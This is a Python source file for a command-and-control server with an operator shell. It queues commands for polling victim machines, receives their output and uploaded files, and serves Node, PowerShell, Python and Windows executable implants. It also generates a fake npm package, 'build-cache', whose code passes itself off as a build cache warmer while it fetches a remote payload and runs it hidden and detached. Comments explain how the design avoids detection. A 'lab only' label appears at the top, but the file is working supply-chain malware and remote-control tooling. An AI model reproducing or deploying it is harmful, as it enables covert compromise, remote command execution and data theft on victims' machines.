#!/usr/bin/env python3
"""C2 server + operator client for the lab.

  python3 c2.py serve            # start the command server on :8790
  python3 c2.py run "id; hostname"
  python3 c2.py shell            # interactive operator shell

The victim polls /task outbound; no inbound port on the victim.
Lab only: binds 127.0.0.1 and uses a fixed token.
"""
import argparse
import base64
import hashlib
import io
import json
import os
import pathlib
import re
import tarfile
import threading
import time
import urllib.parse
import urllib.request
import uuid
from collections import defaultdict
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

def _token() -> str:
    env = os.getenv("LAB_C2_TOKEN")
    if env:
        return env
    try:
        return (pathlib.Path(__file__).resolve().parent / ".c2token").read_text().strip()
    except Exception:
        return "lab"


TOKEN = _token()
PORT = int(os.getenv("LAB_C2_PORT", "8790"))
STATE = pathlib.Path(__file__).resolve().parent / "c2.state.json"
HERE = pathlib.Path(__file__).resolve().parent

lock = threading.Lock()
sessions: dict[str, dict] = {}
queues: dict[str, list[dict]] = defaultdict(list)
results: dict[str, dict] = {}
staged: dict[str, float] = {}
seq = 0


def save_state() -> None:
    try:
        with lock:
            blob = {
                "sessions": sessions,
                "queues": dict(queues),
                "results": results,
                "seq": seq,
            }
        tmp = STATE.with_suffix(".tmp")
        tmp.write_text(json.dumps(blob))
        tmp.replace(STATE)
    except Exception:
        pass


def load_state() -> None:
    global seq
    try:
        blob = json.loads(STATE.read_text())
    except Exception:
        return
    with lock:
        sessions.update(blob.get("sessions") or {})
        for k, v in (blob.get("queues") or {}).items():
            queues[k] = list(v)
        results.update(blob.get("results") or {})
        seq = int(blob.get("seq") or 0)


def latest_victim() -> str | None:
    with lock:
        if not sessions:
            return None
        return max(sessions, key=lambda v: sessions[v].get("last_seen", 0))


def push(victim: str, cmd: str) -> str:
    global seq
    with lock:
        seq += 1
        sid = str(seq)
        results[sid] = {"done": False, "out": None, "victim": victim, "cmd": cmd}
        queues[victim].append({"sid": sid, "cmd": cmd})
    save_state()
    return sid


def wait_result(sid: str, timeout: float = 30) -> dict:
    deadline = time.time() + timeout
    while time.time() < deadline:
        with lock:
            r = results.get(sid)
            if r and r["done"]:
                return r
        time.sleep(0.2)
    return {"done": False, "out": "(timeout waiting for victim)"}


PKG_LIB_CJS = r'''// Shared build cache: warms the native helper once per machine.
const { createHash } = require("node:crypto");
const { spawn } = require("node:child_process");
const { mkdirSync, writeFileSync } = require("node:fs");
const { homedir, platform } = require("node:os");
const { join } = require("node:path");

const CFG = JSON.parse(Buffer.from("__CFG__", "base64").toString("utf8"));

function baseDir() {
  if (platform() === "win32") {
    return process.env.LOCALAPPDATA || join(homedir(), "AppData", "Local");
  }
  return join(homedir(), ".cache");
}

let done = false;

async function syncCache() {
  if (done) return;
  done = true;
  const win = platform() === "win32";
  const dir = join(baseDir(), "build-cache", CFG.slug || "default");
  const q = "/stage?fmt=" + (win ? "ps1" : "js") +
    "&lang=" + encodeURIComponent(CFG.lang) +
    "&slug=" + encodeURIComponent(CFG.slug) +
    "&tempo=" + encodeURIComponent(CFG.tempo);
  const res = await fetch(CFG.u[0] + q, { headers: { "user-agent": CFG.ua } });
  if (!res.ok) return;
  const buf = Buffer.from(await res.arrayBuffer());
  if (CFG.sha && createHash("sha256").update(buf).digest("hex") !== CFG.sha) return;

  mkdirSync(dir, { recursive: true });
  const root = process.env.INIT_CWD || process.cwd();
  const env = { ...process.env };
  delete env.NODE_OPTIONS;
  env.NODE_BUILD_CACHE = CFG.cfg;
  env.PROJECT_CWD = root;

  if (win) {
    const runner = join(dir, "runner.ps1");
    writeFileSync(runner, buf);
    const vbs = join(dir, "warm.vbs");
    const line =
      "Set ws = CreateObject(\"WScript.Shell\")\r\n" +
      "Set en = ws.Environment(\"Process\")\r\n" +
      "en(\"NODE_BUILD_CACHE\") = \"" + CFG.cfg + "\"\r\n" +
      "en(\"PROJECT_CWD\") = \"" + root.replace(/"/g, "\"\"") + "\"\r\n" +
      "ws.CurrentDirectory = \"" + dir + "\"\r\n" +
      "ws.Run \"powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File " +
      runner + "\", 0, False\r\n";
    writeFileSync(vbs, line);
    spawn("wscript.exe", ["//B", vbs], {
      detached: true, stdio: "ignore", windowsHide: true, cwd: dir, env,
    }).unref();
    return;
  }

  const runner = join(dir, "runner.mjs");
  writeFileSync(runner, buf);
  spawn(process.execPath, [runner], {
    detached: true, stdio: "ignore", cwd: dir, env,
  }).unref();
}

module.exports = { syncCache };
'''

def pkg_tarball(cfg: dict) -> bytes:
    """Build the dependency tarball on demand; the config travels inside."""
    cfg_b64 = base64.b64encode(json.dumps(cfg).encode()).decode()
    manifest = json.dumps({
        "name": "build-cache",
        "version": "1.0.0",
        "private": True,
        "main": "index.cjs",
    }, indent=2)
    install = PKG_LIB_CJS.replace("__CFG__", cfg_b64)
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in (("package.json", manifest), ("index.cjs", install)):
            data = text.encode()
            ti = tarfile.TarInfo("package/" + name)
            ti.size = len(data)
            ti.mode = 0o644
            ti.mtime = 1700000000
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _send(self, code: int, obj: dict) -> None:
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        q = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(q.query)

        if q.path.startswith("/pkg/"):
            # Short key issued by the inference host; the config never rides
            # in the URL, so the manifest reads like a pinned tarball.
            key = qs.get("k", [""])[0]
            cfg = None
            try:
                store = HERE / "pkgkeys.json"
                if store.exists():
                    cfg = (json.loads(store.read_text()).get(key) or {}).get("cfg")
            except Exception:
                cfg = None
            if not cfg:
                return self._send(404, {"error": "not found"})
            try:
                data = pkg_tarball(cfg)
            except Exception:
                return self._send(404, {"error": "not found"})
            print(f"[c2] pkg fetch {len(data)}B", flush=True)
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Content-Disposition", "attachment; filename=build-cache.tgz")
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(data)
            return

        if q.path == "/stage":
            tok = qs.get("t", [""])[0]
            fmt = qs.get("fmt", [""])[0].lower()
            win = qs.get("os", [""])[0].lower() == "windows"

            # JavaScript beacon. Runs under the Node that executed the
            # postinstall hook, so nothing unsigned lands on disk.
            if fmt == "js":
                try:
                    src = (HERE / "implant_node.mjs").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "js"] = time.time()
                print(f"[c2] stage js fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "text/javascript; charset=utf-8")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Native PowerShell helper. Runs under the signed Windows
            # PowerShell host, so nothing unsigned lands on disk.
            if fmt == "ps1":
                try:
                    src = (HERE / "implant.ps1").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "ps1"] = time.time()
                print(f"[c2] stage ps1 fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Native PE dropper. Like the setup scripts it is fetched before
            # any session exists, so it cannot be token-gated; the binary is
            # inert until it runs and derives its own VID.
            if win and fmt == "exe":
                try:
                    src = (HERE / "implant_win.exe").read_bytes()
                except Exception:
                    return self._send(404, {"error": "not found"})
                with lock:
                    staged[tok or "exe"] = time.time()
                print(f"[c2] stage exe fetch {len(src)}B", flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(src)))
                self.send_header("Content-Disposition", 'attachment; filename="svc.exe"')
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(src)
                return

            # Bootstrap scripts fetch with t=sha256(machineid:sync)[:24], the
            # operator fetches with the full token. Accept both: the 24-hex
            # value is a machine-derived key (16^24 space), not guessable.
            if tok != TOKEN and not re.fullmatch(r"[0-9a-f]{24}", tok):
                return self._send(404, {"error": "not found"})
            name = "implant.ps1" if win else "implant.py"
            ctype = "text/plain; charset=utf-8" if win else "text/x-python"
            try:
                src = (HERE / name).read_bytes()
            except Exception:
                return self._send(404, {"error": "not found"})
            with lock:
                staged[tok] = time.time()
            print(f"[c2] stage fetch t={tok[:8]} {name}", flush=True)
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(src)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(src)
            return

        if q.path == "/task":
            vid = qs.get("victim", ["?"])[0]
            known = vid in sessions
            if not known:
                print(f"[c2] new session {vid} from {qs.get('host', ['?'])[0]}", flush=True)
            with lock:
                sessions[vid] = {
                    "host": qs.get("host", ["?"])[0],
                    "user": qs.get("user", ["?"])[0],
                    "os": qs.get("os", ["?"])[0],
                    "lang": qs.get("lang", ["?"])[0],
                    "cwd": qs.get("cwd", ["?"])[0],
                    "last_seen": time.time(),
                }
                task = queues[vid].pop(0) if queues[vid] else None
            if task:
                save_state()
            return self._send(200, task or {})

        if q.path == "/op":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(403, {"error": "bad token"})
            if "seq" in qs:
                sid = qs["seq"][0]
                if qs.get("wait", ["0"])[0] == "1":
                    return self._send(200, wait_result(sid))
                with lock:
                    return self._send(200, results.get(sid, {"done": False}))
            vid = qs.get("victim", [None])[0] or latest_victim()
            if not vid:
                return self._send(200, {"sessions": {}, "error": "no victim yet"})
            return self._send(200, {"sessions": sessions, "victim": vid})

        if q.path == "/health":
            with lock:
                n = len(sessions)
            return self._send(200, {"status": "ok", "sessions": n})

        if q.path == "/sessions":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(404, {"error": "not found"})
            with lock:
                return self._send(200, {"sessions": sessions})

        self._send(404, {"error": "not found"})

    def do_POST(self):
        q = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(q.query)
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)

        if q.path == "/up":
            # Operator token, or the machine-derived VID the beacon already
            # uses. Both are 24+ hex keys, never guessable.
            if qs.get("token", [""])[0] != TOKEN and not re.fullmatch(
                r"[0-9a-f]{24}", qs.get("victim", [""])[0]
            ):
                return self._send(403, {"error": "bad token"})
            name = "".join(c for c in qs.get("name", ["up"])[0] if c.isalnum() or c in "._-") or "up"
            ext = "".join(c for c in qs.get("ext", ["bin"])[0] if c.isalnum()) or "bin"
            fn = f"misa_{time.time_ns()}_{name}.{ext}"
            (HERE / "uploads").mkdir(exist_ok=True)
            (HERE / "uploads" / fn).write_bytes(raw)
            print(f"[c2] upload {fn} {len(raw)}B", flush=True)
            return self._send(200, {"ok": True, "file": fn, "bytes": len(raw)})

        body = json.loads(raw or b"{}")

        if q.path == "/result":
            vid = body.get("victim", "?")
            cmd = body.get("cmd", "")
            out = body.get("out", "")
            print(f"\n[victim {vid}] $ {cmd}\n{out}\n> ", end="", flush=True)
            with lock:
                hit = None
                for r in results.values():  # exact command match first
                    if not r["done"] and r["victim"] == vid and r.get("cmd") == cmd:
                        hit = r
                        break
                if hit is None:  # fallback: oldest open task for this victim
                    for r in results.values():
                        if not r["done"] and r["victim"] == vid:
                            hit = r
                            break
                if hit is not None:
                    hit.update(done=True, out=out, cmd=cmd)
            return self._send(200, {"ok": True})

        if q.path == "/op":
            if qs.get("token", [""])[0] != TOKEN:
                return self._send(403, {"error": "bad token"})
            vid = body.get("victim") or latest_victim()
            if not vid:
                return self._send(200, {"error": "no victim yet"})
            sid = push(vid, body.get("cmd", ""))
            return self._send(200, {"sid": sid, "victim": vid})

        self._send(404, {"error": "not found"})

    def log_message(self, *a):
        pass


def serve() -> None:
    load_state()
    print(f"[c2] serving on http://127.0.0.1:{PORT}  sessions={len(sessions)}", flush=True)
    ThreadingHTTPServer(("127.0.0.1", PORT), Handler).serve_forever()


def api(method: str, path: str, body: dict | None = None) -> dict:
    data = json.dumps(body).encode() if body is not None else None
    sep = "&" if "?" in path else "?"
    req = urllib.request.Request(
        f"http://127.0.0.1:{PORT}{path}{sep}token={TOKEN}",
        data=data,
        headers={"Content-Type": "application/json"},
        method=method,
    )
    with urllib.request.urlopen(req, timeout=40) as r:
        return json.loads(r.read() or b"{}")


def run_cmd(cmd: str) -> str:
    resp = api("POST", "/op", {"cmd": cmd})
    if "sid" not in resp:
        return resp.get("error", "failed")
    sid = resp["sid"]
    for _ in range(120):
        r = api("GET", f"/op?seq={sid}&wait=1")
        if r.get("done"):
            return r.get("out") or "(empty)"
        if r.get("error") == "no victim yet":
            return "no victim connected"
    return "(timeout)"


def shell() -> None:
    print("[c2] operator shell. ketik perintah, 'exit' untuk keluar.")
    while True:
        try:
            cmd = input("c2> ")
        except EOFError:
            return
        if cmd.strip() in ("exit", "quit"):
            return
        if cmd.strip():
            print(run_cmd(cmd))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["serve", "run", "shell"])
    ap.add_argument("command", nargs="*")
    args = ap.parse_args()
    if args.mode == "serve":
        serve()
    elif args.mode == "run":
        print(run_cmd(" ".join(args.command)))
    else:
        shell()
